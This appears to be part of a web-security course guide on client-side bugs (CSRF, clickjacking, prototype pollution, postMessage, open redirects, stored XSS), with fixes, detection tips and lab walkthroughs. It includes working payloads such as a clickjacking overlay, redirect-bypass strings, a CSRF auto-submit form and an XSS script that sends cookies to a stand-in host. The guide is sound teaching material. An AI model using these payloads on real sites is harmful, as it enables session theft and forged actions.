| `SameSite=Lax` | Not sent on cross-site POSTs or cross-site subresource requests (images, iframes, fetch) |

| SameSite value | Sent on a request started by another site? |
|---|---|
| `Strict` | Never |
| `Lax` | Only on **top-level GET navigations** (clicking a link) |
| `None` | Always (must also be `Secure`) |

**What Lax does NOT block:**
- **same-site attackers** (sibling subdomains)
- **top-level GETs** (so never change state on GET)
- **Chrome's 2-minute "Lax+POST" window:** cookies set **without** an explicit `SameSite` attribute are treated as Lax, but Chrome still sends them on top-level cross-site POSTs for the first **2 minutes (120 s)** after they're set. Always set `SameSite` explicitly.

**(b) Origin / Fetch Metadata check** (enforced by the server, no stored state):
```python
def origin_ok(req):
    origin = req.headers.get("Origin")
    if origin is not None and origin != APP_ORIGIN:            # exact origin, not site
        return False
    site = req.headers.get("Sec-Fetch-Site")
    if site is not None and site not in ("same-origin",):       # add "none" for user-typed navigations if needed
        return False
    return True
```
1. If an `Origin` header is present, it must **exactly** equal your app's origin (e.g. `https://app.bank.example`). Comparing the full origin, not the site, is what stops sibling subdomains.
2. If `Sec-Fetch-Site` is present, it must be `same-origin`. (`none` means the user typed the URL or used a bookmark; allow it if you need to.)
3. Page JavaScript **can't forge** either header (they're forbidden headers).

**The limit:** old browsers and some privacy extensions don't send them. So "header absent" can't mean "allowed" for high-value actions. That's why (c) exists.

> **Note:** browsers send `Origin` on POST (and other non-GET/HEAD) requests and on CORS requests, but **not** on a plain cross-site GET navigation or an `<img>` load. Another reason state-changing GETs are unprotected.

**(c) Synchronizer token** (a secret in the form, checked by the server):
```python
csrf_token = hmac.new(CSRF_KEY, session_id.encode(), hashlib.sha256).hexdigest()
# render:  <input type="hidden" name="csrf_token" value="{csrf_token}">
# verify:  hmac.compare_digest(form["csrf_token"], csrf_token)
```
1. The token = HMAC-SHA256 of the session ID, using a server-only secret key. No need to store it.
2. Your own form includes it as a hidden field.
3. On submit, the server recomputes it and compares with `hmac.compare_digest` (constant-time, so timing doesn't leak how many characters matched).
4. The attacker **can't read** your form (SOP), so can't learn the token.
5. Because it's bound to the session, the attacker's **own** valid token (from their own account) is useless for the victim's session.

**Alternatives:**
- **Signed double-submit cookie:** the token is in a cookie *and* in a header/body field, and the cookie is HMAC-bound to the session. The **unsigned** version is broken by **cookie tossing**: a sibling subdomain sets `Domain=example.com` cookies, so it can plant a known token and send the matching field.
- **Custom request header** for XHR/fetch-only APIs (e.g. `X-Requested-With`). A cross-origin page can't add a custom header without a CORS preflight, which your server will refuse.

**Why the combination is enough:** each defense removes a different capability.

| Attacker | What stops them |
|---|---|
| Cross-site (`evil.example`) | SameSite: they don't get the cookie |
| Same-site sibling (`blog.bank.example`) | Exact-origin check: wrong `Origin` |
| Same-site sibling in an old browser (no `Origin`) | The token: they don't have it |

**Not covered by any of them:**
- **XSS on your own origin.** Its script can read the token and the browser sends the correct `Origin`.
- **State-changing GETs.**

#### How to detect it in production (§7.4)

- Count CSRF-check failures **by reason** and **by `Origin`**. A spike from one external origin = an active campaign. Failures from your own subdomains = a subdomain may be compromised.
- Alert on `Sec-Fetch-Site: cross-site` POSTs reaching state-changing routes.
- Watch for bursts of **identical** state changes (the same `to` account) from many different users.

---

### 3.8 Clickjacking (README §8)

#### How it works (§8.1)

**One-line idea:** the attacker shows your real page in an invisible frame, lined up under a fake button, so the victim's click hits your button.

**Analogy:** a "free prize" sticker placed over the "delete account" button on a touchscreen.

```html
<style>
  iframe { position:absolute; top:-420px; left:-80px; width:1000px; height:900px; opacity:0.0001; z-index:2 }
  button { position:absolute; top:40px; left:40px; z-index:1 }
</style>
<button>Click to claim your prize</button>
<iframe src="https://bank.example/settings/delete-account"></iframe>
```
1. The iframe loads the real bank page, with the victim's logged-in session.
2. `top:-420px; left:-80px` shifts it so the real "Delete account" button sits exactly over the decoy button.
3. `opacity:0.0001` makes it practically invisible; `z-index:2` puts it **on top** of the decoy (`z-index:1`).
4. The victim clicks "claim your prize". The click goes to the top layer: the real, authenticated "Delete account" button.

**Variants:** multi-step attacks (drag and drop, double-click timing), **cursorjacking** (a fake cursor drawn away from the real one), and hijacking permission prompts (camera, OAuth "Allow" buttons).

#### The fix (§8.2)

```
Content-Security-Policy: frame-ancestors 'none'          # or 'self' / explicit partner origins
X-Frame-Options: DENY                                     # for legacy browsers
```
- `frame-ancestors 'none'`: no site may frame this page. `'self'` = only your own origin. Or list exact partner origins.
- `X-Frame-Options: DENY`: the older header with the same effect, for old browsers.

**Extra layers:**
- `SameSite=Lax/Strict` cookies: a **cross-site iframe doesn't get Lax cookies**, so the framed page shows logged out. Nothing dangerous to click.
- For OAuth consent and payment confirmations: require a fresh, deliberate interaction, e.g. ignore clicks within N milliseconds of the page becoming visible. The **Intersection Observer v2** API can check that the element is really visible.

**Why it works:** the browser refuses to render your page inside a frame it's not allowed in. **Nothing is there to click.**

**Don't rely on JavaScript "frame-busting"** like `if (top !== self) top.location = self.location`. It's bypassable:
- a **sandboxed iframe** without `allow-top-navigation` blocks the redirect
- the **`onbeforeunload` trick**: the attacker's page asks the user to cancel the navigation away
- **double framing**: frame-busting code in a nested frame can be blocked by the outer page

Use the headers.

**Detection:** CSP `frame-ancestors` violation reports; requests with `Sec-Fetch-Dest: iframe` for sensitive pages coming from cross-site.

---

### 3.9 Prototype pollution (README §9)

#### How it works (§9.1)

**One-line idea:** in JavaScript, if an attacker can write to `Object.prototype`, **every object** in the program suddenly has the attacker's property.

**Analogy:** every form in an office is printed from one master template. Tamper with the master, and every new form already has "Approved: yes" ticked.

**Background:**
- JavaScript objects inherit missing properties through a **prototype chain**. A plain object `{}` inherits from `Object.prototype`, which inherits from `null`.
- `const s = { user: "guest" }; s.isAdmin` → `s` has no own `isAdmin`, so JS looks it up on `Object.prototype`.
- `obj["__proto__"]` is a special *getter* on `Object.prototype` that **returns the object's prototype**, i.e. `Object.prototype` itself.
- `JSON.parse('{"__proto__": {...}}')` creates an ordinary **own** property literally named `"__proto__"`. (An object literal `{__proto__: {...}}` in code does *not*; it sets the prototype instead.)
- The other path to the prototype is `obj.constructor.prototype` (`constructor` is the `Object` function, whose `.prototype` is `Object.prototype`).

**The attack, step by step:**
1. The attacker sends `{"__proto__": {"isAdmin": true}}`.
2. `JSON.parse` makes an own key `"__proto__"`.
3. `deepMerge(settings, payload)` loops over keys and reaches `"__proto__"`.
4. It reads `target["__proto__"]`, which the getter turns into **`Object.prototype`**.
5. It recurses: `deepMerge(Object.prototype, {"isAdmin": true})` sets `Object.prototype.isAdmin = true`.
6. Later: `const session = { user: "guest" }; session.isAdmin` → **`true`** (inherited). The guest is now admin.

The pollution lasts for the whole **realm** (the Node process, or the browser page) until it restarts.

#### Sources and gadgets (§9.2)

You need two things: a **source** (where pollution happens) and a **gadget** (code that does something bad because of the polluted property).

**Sources:**
- Recursive merge / extend / clone: `lodash.merge` < 4.17.11, `jQuery.extend(true, ...)` < 3.4.0, `hoek`, `deep-extend`.
- Path setters: `_.set(obj, "a.__proto__.b", v)`, `dot-prop`, `object-path`.
- Query-string parsers: `qs` with `a[__proto__][b]=1` (old versions).
- In browsers: URL fragment/parameter parsers.

**Gadgets:**
- **Authorization checks on optional properties:** `if (user.isAdmin)`.
- **Options objects:** `spawn(cmd, args, {})` reads `shell`, `env`, `argv0` from the options. Polluting them has led to **remote code execution (RCE)**.
- **Template engines:** EJS `outputFunctionName`, Pug `block`, Handlebars compiler options (these get pasted into generated code).
- **Client-side libraries** that turn a polluted `innerHTML` / `srcdoc` / `src` default into DOM XSS (see BlackFan's "client-side prototype pollution" gadget collection).

#### Vulnerable and patched code (§9.3, Lab 08.3)

```js
// Vulnerable
for (const key in source) {
  if (isObject(source[key])) { if (!isObject(target[key])) target[key] = {}; deepMerge(target[key], source[key]); }
  else target[key] = source[key];
}
// Patched
const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
for (const key of Object.keys(source)) {
  if (FORBIDDEN.has(key)) continue;
  ... recurse only into plain objects, new intermediates = Object.create(null) ...
}
// and fix the gadget:
const isAdmin = (s) => Object.hasOwn(s, 'isAdmin') && s.isAdmin === true;
```
- **Skip the three magic names** `__proto__`, `constructor`, `prototype`. Those are the only names that climb to a prototype.
- **`Object.keys`** gives only *own* keys (`for...in` also walks inherited ones).
- **Recurse only into plain objects**, and make new sub-objects with `Object.create(null)`: an object with **no prototype at all**, so there's nothing to climb.
- **Fix the gadget too:** `Object.hasOwn(s, 'isAdmin')` ignores inherited properties, so even pollution from some *other* library can't make a guest admin.

**More hardening:**
- Use a `Map` for user-keyed data (map keys are never prototype properties).
- Schema validation that rejects unknown keys.
- `Object.freeze(Object.prototype)` at startup (test it; some libraries break).
- `node --disable-proto=delete` removes the `__proto__` accessor entirely.
- Deno and some other runtimes disable `__proto__` by default.

**Detection:**
- Inputs containing `__proto__`, `constructor`, `prototype`.
- A **runtime canary**: periodically compare `Object.getOwnPropertyNames(Object.prototype)` with a snapshot taken at startup, and alert on new names.
- **SCA** for known-vulnerable merge libraries.

---

### 3.10 postMessage bugs (README §10)

#### How it works (§10.1)

**One-line idea:** `window.postMessage(data, targetOrigin)` is the approved way for windows and frames from different origins to talk. Each side has a classic bug.

**Analogy:** a walkie-talkie channel. The receiver must check *who* is talking; the sender must check *who* is listening.

**Receiver bug: no origin check.** Any site that can get a handle to your window (by opening it with `window.open` or framing it) can send it commands:
```js
window.addEventListener("message", (e) => {
  document.getElementById("preview").innerHTML = e.data.html;      // no origin check + DOM XSS sink
  if (e.data.action === "setToken") localStorage.token = e.data.token;
});
```
An attacker page frames you and posts `{html: "<img src=x onerror=...>"}`: DOM XSS. Or posts `setToken` to swap in the attacker's token.

**Sender bug: `"*"` as the target.**
```js
popup.postMessage({ token: accessToken }, "*");    // attacker navigated the popup
```
`"*"` means "deliver to whoever is in that window right now". If the attacker has navigated the popup to their own site, the token goes to them.

**Broken origin checks are as common as missing ones:**

| Check | Why it fails |
|---|---|
| `e.origin.indexOf("example.com") > -1` | `https://example.com.evil.net` contains it |
| `e.origin.startsWith("https://example.com")` | `https://example.com.evil.net` starts with it |
| `/https:\/\/.*\.example\.com/.test(e.origin)` | No `^`/`$` anchors, so it matches anywhere in the string; `.*` matches anything |

#### The fix (§10.2)

```js
const TRUSTED = new Set(["https://app.example.com", "https://widgets.example.com"]);
window.addEventListener("message", (e) => {
  if (!TRUSTED.has(e.origin)) return;                       // exact origin match
  if (e.source !== expectedFrame.contentWindow) return;     // and the expected window
  const msg = validate(e.data);                             // schema-validate the data
  if (!msg) return;
  preview.textContent = msg.text;                            // safe sink
});
otherWindow.postMessage(payload, "https://app.example.com"); // explicit target origin
```
1. **Exact origin** from a fixed set (a full string comparison, no substrings).
2. **`e.source`** must be the window you expect (e.g. your own widget frame).
3. **Validate the data's shape** before using it.
4. Use a **safe sink** (`textContent`).
5. When **sending**, always name the exact target origin. Never send secrets to `"*"`.

**Detection:** grep for `addEventListener("message"` handlers that never mention `e.origin`, and for `postMessage(..., "*")` carrying secrets. Burp DOM Invader can trace postMessage traffic.

---

### 3.11 Open redirects (README §11)

#### How it works and breaks (§11.1)

```python
@app.get("/login")
def login():
    ...
    return redirect(request.args.get("next", "/"))      # /login?next=https://evil.example
```
**One-line idea:** your site will send users to any URL the attacker puts in `next`.

On its own it's "low severity": it helps phishing, because the link starts with your real domain. But it's a **key link in attack chains**:
- **OAuth token theft** (Module 09): if `redirect_uri` validation allows any path on your domain, `https://client.example/redirect?url=https://evil` forwards the authorization code or token to the attacker. Tokens in the URL fragment (`#access_token=...`) survive redirects.
- **SSRF filter bypass** (Module 10): an allowlisted host redirects the server to `169.254.169.254` (the cloud metadata service).
- **CSP bypass** with allowlisted hosts that redirect.
- **SameSite bypass:** a client-side redirect on your own site turns a cross-site start into a final same-site request.
- **`javascript:` redirect targets** in client-side routers become DOM XSS.

**Bypass payloads for naive checks** (e.g. "starts with `/`" or "contains `good.example`"):

| Payload | Why it gets through |
|---|---|
| `//evil.example` | Starts with `/`, but `//` means "another host, same scheme" |
| `/\evil.example` | Browsers treat `\` like `/`, so this is `//evil.example` |
| `https:evil.example` | Browsers read it as `https://evil.example` |
| `https://good.example@evil.example` | Everything before `@` is a username; the host is `evil.example` |
| `https://good.example.evil.example` | Contains "good.example", but the real domain is `evil.example` |
| `%2F%2Fevil.example` | URL-encoded `//`; decoded later |
| `\/\/evil.example` | Backslashes become slashes |
| `/%09/evil.example` | `%09` is a tab; some parsers strip it, leaving `//evil.example` |

#### The fix (§11.2)

```python
def safe_next(target: str) -> str:
    if not target or not target.startswith("/") or target.startswith(("//", "/\\")) or any(c in target for c in "\\\r\n\t"):
        return "/"
    return target                                  # same-origin relative path only
```
Allow only: non-empty, starts with `/`, does **not** start with `//` or `/\`, and contains **no** backslash, carriage return, newline or tab. Anything else goes to `/`.

**Better:**
- Redirect to a server-side **identifier** (`?next=orders`) that maps to a fixed path.
- Or **sign** the `next` value with an HMAC when you generate it, and verify the signature.
- For OAuth: **exact** `redirect_uri` matching (Module 09).

**Detection:** logs of redirects whose `Location` host isn't yours; referral spikes from your redirect endpoint in phishing reports.

---

### 3.12 Other client-side bug classes (README §12)

| Class | How it works (plain English) | Defense |
|---|---|---|
| **DOM clobbering** | HTML elements with `id`/`name` become global variables and form properties. `<form id=config><input name=apiUrl value=//evil>` makes `window.config.apiUrl` attacker-controlled when code does `window.config \|\| defaults`. No script needed, so it gets past sanitizers that allow `id`. | Don't read config from globals; DOMPurify's `SANITIZE_DOM`; declare variables with `const` |
| **XS-Leaks** (cross-site leaks) | Another site can't read your pages, but it can **observe side effects**: how many frames a page has, load timing, error events, cache hits. That leaks facts like "is logged in" or "this search had results". | SameSite, COOP, CORP, a Fetch Metadata isolation policy (Module 06) |
| **CSS injection** | Attribute selectors leak a token one character at a time: `input[value^=a]{background:url(//evil/a)}` loads `//evil/a` only if the value **starts with** `a`. Repeat for each character. | Never let users inject CSS; CSP `style-src`; remember tokens in the DOM are readable this way |
| **Tabnabbing** | A page you opened with `target=_blank` runs `window.opener.location = phishing`, swapping *your* original tab for a fake login page | Browsers now imply `rel=noopener` for `target=_blank`; COOP `same-origin` |
| **Service worker abuse** | XSS + a way to upload a same-origin JS file → register a service worker that intercepts **all** requests, and keeps doing it after the XSS is fixed | Serve uploads from a separate origin; `Service-Worker-Allowed` scope header; CSP `worker-src` |
| **Client-side template injection** | AngularJS evaluates `{{...}}` in the page. Server-rendered user text `{{constructor.constructor('alert(1)')()}}` inside an `ng-app` runs code: `constructor.constructor` is the `Function` constructor, which builds and calls a function from the string. HTML escaping doesn't touch `{{ }}`. | Don't mix server templates with client template syntax; `ng-non-bindable` |
| **Cache / stale UI attacks** | Sensitive pages are restored from the **bfcache** (back-forward cache) after logout, so the next person presses Back and sees them | `Cache-Control: no-store` on authenticated pages; `Clear-Site-Data` on logout |
| **Third-party script compromise** | Analytics and chat widgets run with your origin's full powers. Magecart (card-skimming scripts), Polyfill.io (2024) | Self-host; Subresource Integrity (`integrity="sha384-..."`); CSP; put widgets in iframes |

(COOP = Cross-Origin-Opener-Policy, cuts the link between your window and windows that opened it. CORP = Cross-Origin-Resource-Policy, stops other sites embedding your resources.)

> **In production:** inventory every third-party script on authenticated pages. **Each one is code running as your users.** The 2024 polyfill.io domain takeover shipped malicious JS to sites that had loaded the script for years. SRI would have blocked the modified file, and so would self-hosting.

---

### 3.13 Worked example: a code review (README §13)

A pull request adds a "share your profile" page:
```js
// profile.js
const params = new URLSearchParams(location.search);
document.querySelector("#bio").innerHTML = params.get("bio");                      // (1)
document.querySelector("#site").href = params.get("site");                         // (2)
window.addEventListener("message", e => { if (e.origin.includes("partner.com"))    // (3)
  document.querySelector("#badge").innerHTML = e.data; });
fetch("/api/profile", {method: "POST", body: JSON.stringify(state),
                       headers: {"Content-Type": "text/plain"}});                  // (4)
```

| # | Bug | Exploit | Fix |
|---|---|---|---|
| 1 | DOM XSS: URL param → `innerHTML` | `?bio=<img src=x onerror=...>` | `textContent`; or DOMPurify behind a Trusted Types policy |
| 2 | `javascript:` URL into `href` | `?site=javascript:fetch(...)`, runs when clicked | Parse with `new URL()`, allow only `http:` / `https:` |
| 3 | Substring origin check + HTML sink | Host a page on `partner.com.evil.io`, frame the profile, post HTML | Exact origin set; `textContent`; check `e.source` |
| 4 | `text/plain` "JSON" POST avoids the preflight, so it's CSRF-able if the server parses the body as JSON and uses cookie auth | A cross-site form with `enctype=text/plain` crafting a body like `{"x":"=..."}` | Require `application/json` **and** a CSRF token / Origin check |

**How bug 4's form trick works:** a `text/plain` form sends `name=value`. The attacker picks the input's name as `{"x":"` and the value as `"}` (or similar), so the body becomes `{"x":"="}`, which is valid JSON. The browser sends it cross-site with no preflight, because `text/plain` is a "simple" content type.

**Then add guardrails** so the next PR can't bring the bugs back:
- CSP with Trusted Types in **report-only** mode
- the ESLint rule **`no-unsanitized`**
- a **Semgrep** rule flagging `.includes(` / `.indexOf(` on `e.origin`

---

### 3.14 Further reading and ethics

**Further reading** (from the README):
- OWASP Cheat Sheets: Cross Site Scripting Prevention, DOM based XSS Prevention, Cross-Site Request Forgery Prevention, Clickjacking Defense, HTML5 Security (postMessage).
- WHATWG HTML Standard, §13.2 "Parsing HTML documents" (tokenizer states, tree construction).
- W3C Trusted Types spec; web.dev "Prevent DOM-based cross-site scripting vulnerabilities with Trusted Types".
- Cure53 DOMPurify (README and security notes); Michał Bentkowski, "Mutation XSS via namespace confusion" (2020).
- Lekies et al., "Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets", CCS 2017.
- Research on client- and server-side prototype pollution (Kang, Song et al.); Olivier Arteau, "Prototype pollution attack in NodeJS application" (NorthSec 2018); Gareth Heyes, "Server-side prototype pollution" (PortSwigger Research, 2023).
- RFC 6265bis (SameSite); W3C Fetch Metadata Request Headers; web.dev "Protect your resources from web attacks with Fetch Metadata".
- Rydstedt et al., "Busting Frame Busting", Stanford, 2010.
- PortSwigger Web Security Academy: XSS, CSRF, clickjacking, DOM-based vulnerabilities, prototype pollution.

**Ethics and law:**
- XSS and CSRF payloads run in **other people's** browsers and act **as them**. Only test the labs, your own deployments, or bug-bounty programs that allow it.
- On real targets use **harmless proofs**: `alert(document.domain)`, or a callback to your own server that captures no data. Never take real users' data.
- **Stored payloads fire for every visitor** until removed. Clean up immediately and coordinate with the owner.
- Blind-XSS tools that phone home from internal admin panels must be explicitly in scope.
- Unauthorized testing is illegal under laws like the US **CFAA** and the UK **Computer Misuse Act**.

---

## 4. Labs, with full answers

Each lab follows the same pattern: attack `vulnerable/`, fix it in `patched/`, and `bash test.sh` checks that the exploit **succeeds against `vulnerable/` and fails against `patched/`**, plus a functional check that the patched app still works for normal users.

**How to run them:** `bash test.sh` from each lab folder. That works directly on a Mac (stdlib Python, plus Node for 08.3). `make test-labs M=08` from the repo root runs all three (on Linux or a Mac). All servers bind to `127.0.0.1` only.

**Results when this sheet was written (macOS, Python 3, Node v23.7.0): all three PASS, exit code 0.**

### Lab 08.1: Stored XSS in a comment board

[LAB.md](../modules/08-client-side/labs/stored-xss-comments/LAB.md) · [SOLUTION.md](../modules/08-client-side/labs/stored-xss-comments/SOLUTION.md) · ★★☆☆☆ · 45–60 min · port **19081** · stdlib only · folder `modules/08-client-side/labs/stored-xss-comments`

**Goal:** plant payloads that run in **every visitor's** browser, then fix the rendering with contextual output encoding, plus a nonce CSP as a second layer.

**The setup:** `GET /` lists comments; `POST /comment` takes form fields `author` (cut to 200 chars) and `text` (cut to 2000), then answers **303** (redirect to `/`). No browser is needed: `exploit/html_exec_check.py` reads the rendered HTML like a browser's tokenizer, finds script-running spots that contain your marker, and applies the page's CSP to decide if each would really run.

**The bug:** `vulnerable/server.py`, `render()` (lines 24–29). Lines 26–27:
```python
f'<li><span class="author" title="{c["author"]}">{c["author"]}</span>'   # BUG: attribute + element ctx
f'<p class="text">{c["text"]}</p></li>'                                    # BUG: element ctx
```
Stored values are pasted raw into two contexts: a double-quoted attribute and element content. No encoding, and no CSP header.

Which characters break each context:
| Context | Breaks on |
|---|---|
| Element content `<p>…</p>` | `<` (starts a tag) |
| Double-quoted attribute `title="…"` | `"` (ends the attribute) |
| URL attribute `href="…"` | `javascript:` (needs no `<` or `"` at all) |

**The attack, step by step:**

1. Start it and post a harmless comment:
   ```bash
   cd modules/08-client-side/labs/stored-xss-comments
   python3 vulnerable/server.py 19081 &
   curl -s -X POST localhost:19081/comment --data-urlencode 'author=bob' --data-urlencode 'text=<b>hi</b>' -o /dev/null -w "post=%{http_code}\n"
   curl -s localhost:19081/ | grep -A1 bob
   ```
   SOLUTION.md's output: `post=303`, then `<li><span class="author" title="bob">bob</span><p class="text"><b>hi</b></p></li>`. The `<b>` was stored and rendered raw: the server lets users write markup. That's the door.

2. Attribute breakout (real output, run while writing this sheet):
   ```bash
   curl -s -X POST localhost:19081/comment --data-urlencode 'author=" onmouseover="alert(1)" x="' --data-urlencode 'text=hi' -o /dev/null
   curl -s localhost:19081/ | grep onmouseover
   ```
   ```
   <li><span class="author" title="" onmouseover="alert(1)" x="">" onmouseover="alert(1)" x="</span><p class="text">hi</p></li>
   ```
   Read the tag: `title=""` (closed early), a brand-new `onmouseover="alert(1)"`, then `x=""` swallowing the leftover quote. Hovering the name runs the code.

3. Run the full exploit: `python3 exploit/exploit.py 19081`. It posts five payloads, each tagged with a random marker like `XSS558972f6` so the checker only counts *injected* sinks:

   | # | Field | Payload | Context / technique |
   |---|---|---|---|
   | 1 | text | `<script>/*m*/fetch('//evil.example/c?'+document.cookie)</script>` | Element content: a real script that sends cookies away |
   | 2 | text | `<img src=x onerror="alert('m')">` | Element content: event handler |
   | 3 | author | `" onmouseover="alert('m')" x="` | Attribute: stay in the tag, add a handler |
   | 4 | author | `"><svg onload=alert('m')>` | Attribute → element breakout |
   | 5 | text | `<a href="javascript:alert('m')">click</a>` | URL context |

   Real output (from `test.sh`, run while writing this sheet):
   ```
   [*] CSP: None
   [*] payload text visible but HTML-escaped: False
   [+] inline-script   /*XSS558972f6*/fetch('//evil.example/c?'+document.cookie) executes=True (no CSP)
   [+] event-handler   <img onerror=...>                             executes=True (no CSP)
   [+] event-handler   <span onmouseover=...>                        executes=True (no CSP)
   [+] event-handler   <svg onload=...>                              executes=True (no CSP)
   [+] event-handler   <svg onload=...>                              executes=True (no CSP)
   [+] javascript-url  <a href=javascript:...>                       executes=True (no CSP)
   EXPLOIT SUCCEEDED: an injected payload would run in every visitor's browser
   ```
   **Six** sinks from five payloads: payload 4 is in `author`, which appears twice (attribute *and* element text), so `<svg onload>` shows up twice. With no CSP, all of them would run.

**How the checker decides** (`exploit/html_exec_check.py`):
1. Tokenizes the page and records sinks containing the marker: `<script>` bodies (`inline-script`), `on*` attributes (`event-handler`), `javascript:` URLs in `href`/`src`/`action`/`formaction`/`data`, and `<iframe srcdoc>` with a script.
2. Applies the CSP roughly like CSP3: an inline `<script>` runs only with a matching nonce, or with `'unsafe-inline'` **and no nonce/hash in the policy** (a nonce makes browsers ignore `'unsafe-inline'`). Event handlers and `javascript:` URLs can never carry a nonce, so they need `'unsafe-inline'` (or `'unsafe-hashes'` plus a hash of that exact handler).
3. Success = at least one injected sink would *actually run*. Stricter and more honest than "the payload appears in the HTML".

> As in real CSP, `'unsafe-hashes'` only allows a handler whose **hash** is also listed; `'unsafe-hashes'` alone allows nothing.

**The fix** (`patched/server.py`):
```python
e = lambda s: html.escape(s, quote=True)          # line 28: encodes & < > " '
f'<li><span class="author" title="{e(c["author"])}">{e(c["author"])}</span>'
f'<p class="text">{e(c["text"])}</p></li>'
# per response (lines 55–61):
nonce = base64.b64encode(os.urandom(18)).decode()   # 18 random bytes → 24 base64 chars
Content-Security-Policy: script-src 'nonce-<nonce>' 'strict-dynamic'; object-src 'none'; base-uri 'none'
X-Content-Type-Options: nosniff
```
The page's own script carries the nonce: `<script nonce="{nonce}">/* first-party app script */</script>`.

| Change | Why it closes the hole |
|---|---|
| `html.escape(s, quote=True)` at render time (main fix) | `<`→`&lt;`, `>`→`&gt;`, `"`→`&quot;`, `&`→`&amp;`, `'`→`&#x27;`. The tokenizer reads them as text: they can't start a tag or end an attribute. Correct for both contexts here (HTML text and *quoted* attribute). |
| Encode on output, store raw | The database keeps exactly what the user typed; each output applies its own encoding. That's why `<3` and `"quotes"` still display correctly. |
| Per-response nonce CSP (defense in depth) | If a future template forgets to encode, injected `<script>` (no nonce) won't run, and inline handlers / `javascript:` URLs never run under a nonce policy. `object-src 'none'` and `base-uri 'none'` close common bypasses. |
| `X-Content-Type-Options: nosniff` | Stops the browser re-interpreting the response as another content type. |

The `javascript:` link is also neutralised, because the whole `<a ...>` tag is now text.

**Proof the escaping works** (real output, run while writing this sheet):
```
<li><span class="author" title="&quot; onmouseover=&quot;alert(1)&quot; x=&quot;">&quot; onmouseover=&quot;alert(1)&quot; x=&quot;</span><p class="text">&lt;script&gt;alert(1)&lt;/script&gt;</p></li>
```
The breakout is now one harmless `title` value (every quote is `&quot;`), and the script is literal text. (A plain `grep onmouseover` still prints this line, because the word is there as text; what's gone is the *attribute*. `grep 'onmouseover="'` prints nothing.)

**Proof the CSP alone blocks unescaped payloads** (SOLUTION.md's check, feeding raw HTML straight to the checker with the patched policy):
```
inline-script executes= False | blocked by nonce/hash policy
event-handler executes= False | inline handlers blocked by CSP
```
With `csp=None` the same HTML gives `executes=True` for both. That's the independent second barrier.

**What the fix does NOT cover:**
- **Other contexts.** A user URL in a real `href="{url}"` needs a scheme allowlist (`http`/`https`/`mailto`); `html.escape` won't stop `javascript:`. Data inside `<script>` needs JSON encoding plus escaping `<`. CSS needs its own escaping.
- **DOM XSS:** server-side encoding doesn't touch `innerHTML` in client JS (use Trusted Types).
- **A stolen or guessed nonce**, or adding `'unsafe-inline'`, reopens inline execution. Keep the nonce random and per response.

**Detection ideas:** CSP `report-to` violations for `script-src-elem` / `script-src-attr` on the comment page (a burst = someone trying payloads); log (don't block) stored comments matching `<script`, `on\w+=`, `javascript:` as a threat signal; a DAST check that posts a unique marker and inspects the page (exactly what this checker does).

**What test.sh checks:**
1. Starts `vulnerable/server.py` on 19081, runs `exploit.py`: must exit **0** and print `EXPLOIT SUCCEEDED`.
2. Starts `patched/`, runs `exploit.py`: must exit **1** and print `EXPLOIT FAILED`.
3. Functional check: `exploit.py --legit` posts `I <3 tags like <b>bold</b> & "quotes"` and requires it to appear as `I &lt;3 tags like &lt;b&gt;bold&lt;/b&gt; &amp; &quot;quotes&quot;` (shown as text, not rejected or mangled).

Real output against patched (run while writing this sheet):
```
== exploit vs patched ==
[*] CSP: "script-src 'nonce-hxI9j1RhfARhV3qnGkICBWdi' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
[*] payload text visible but HTML-escaped: True
EXPLOIT FAILED: no executable injected sink
== functional check vs patched ==
comment rendered as text: True
PASS: exploit succeeds on vulnerable, fails on patched
```
Result: **PASS**.

**Common mistakes:**
| Symptom | Cause | Fix |
|---|---|---|
| The shell eats `<`, `"`, `&` | Unquoted curl data | `--data-urlencode 'text=...'` with single quotes |
| Posting "returns nothing" | It's a 303 redirect | `-o /dev/null -w "%{http_code}"`, then `curl /` |
| Patched page shows `&lt;b&gt;` and you think it's broken | That's correct: markup shown as text | Nothing to fix |
| Attribute breakout still works after "escaping" | `html.escape(s)` without `quote=True` | Use `quote=True` |
| CSP added but exploit still passes | `'unsafe-inline'` in the policy | Use a per-response nonce only |
| `javascript:` link still runs | Escaping doesn't neutralise schemes | Scheme allowlist for real `href`s |
| `Address already in use` | Old server on 19081 | `kill %1` or `pkill -f "server.py 19081"` |

**Stretch goals:** add a "website" field as `<a href="{url}">`, exploit with `javascript:`, fix with a scheme allowlist; add Markdown rendering and sanitize with `nh3`/`bleach`/DOMPurify, then try mXSS payloads; render data into `<script>var data = {...}</script>`, break out with `</script><script>`, fix with `json.dumps(...).replace("<", "\\u003c")`.

---

### Lab 08.2: CSRF, forging a bank transfer

[LAB.md](../modules/08-client-side/labs/csrf-bank-transfer/LAB.md) · [SOLUTION.md](../modules/08-client-side/labs/csrf-bank-transfer/SOLUTION.md) · ★★☆☆☆ · 45–60 min · port **19082** · stdlib only · folder `modules/08-client-side/labs/csrf-bank-transfer`

**Goal:** make the victim's browser send a transfer from an attacker page, then add three independent defenses and watch each one stop a different attacker.

**The setup:**
- Bank endpoints: `POST /login` (user, password → session cookie), `GET /balance` (JSON), `GET /transfer` (the HTML form), `POST /transfer` (to, amount → moves money).
- Users: `victim` / `victim-pw` with balance **1000**; `mallory` / `mallory-pw` with **0**.
- `exploit/csrf_browser.py` is a **browser model**: it stores cookies (with `__Host-` rules), decides whether to attach them based on SameSite (including Chrome's 2-minute Lax+POST exception), and adds the `Origin` and `Sec-Fetch-*` headers a real browser would. The bank really listens on `127.0.0.1`, but the model treats it as `https://app.bank.example` so "site" means something:

| Origin | Relation to the bank |
|---|---|
| `https://app.bank.example` | The bank itself (first party) |
| `https://blog.bank.example` | Sibling subdomain: **different origin, same site** |
| `https://evil.example` | Unrelated: **cross-site** |

**The bug:** `vulnerable/server.py`:
- Line 72: the session cookie is `session=...; Path=/; HttpOnly; Secure; SameSite=None` ("so the embedded widget works"), so it's sent on cross-site POSTs.
- Line 78: `f = self.form()  # BUG: no token, no origin check`. The only proof of intent is `self.user()`, which just reads the cookie. Then `BALANCES[u] -= amount; BALANCES[to] += amount`.

**The attacker page:**
```html
<form id=f method=POST action="https://app.bank.example/transfer">
  <input name=to value=mallory><input name=amount value=300>
</form><script>f.submit()</script>
```
The victim just has to load it while logged in.

**The attack:**
```bash
cd modules/08-client-side/labs/csrf-bank-transfer
python3 vulnerable/server.py 19082 &
python3 exploit/exploit.py 19082
```
What `exploit.py` does:
1. The victim logs in on the bank's own site (`first_party POST /login`). The browser model stores the cookie.
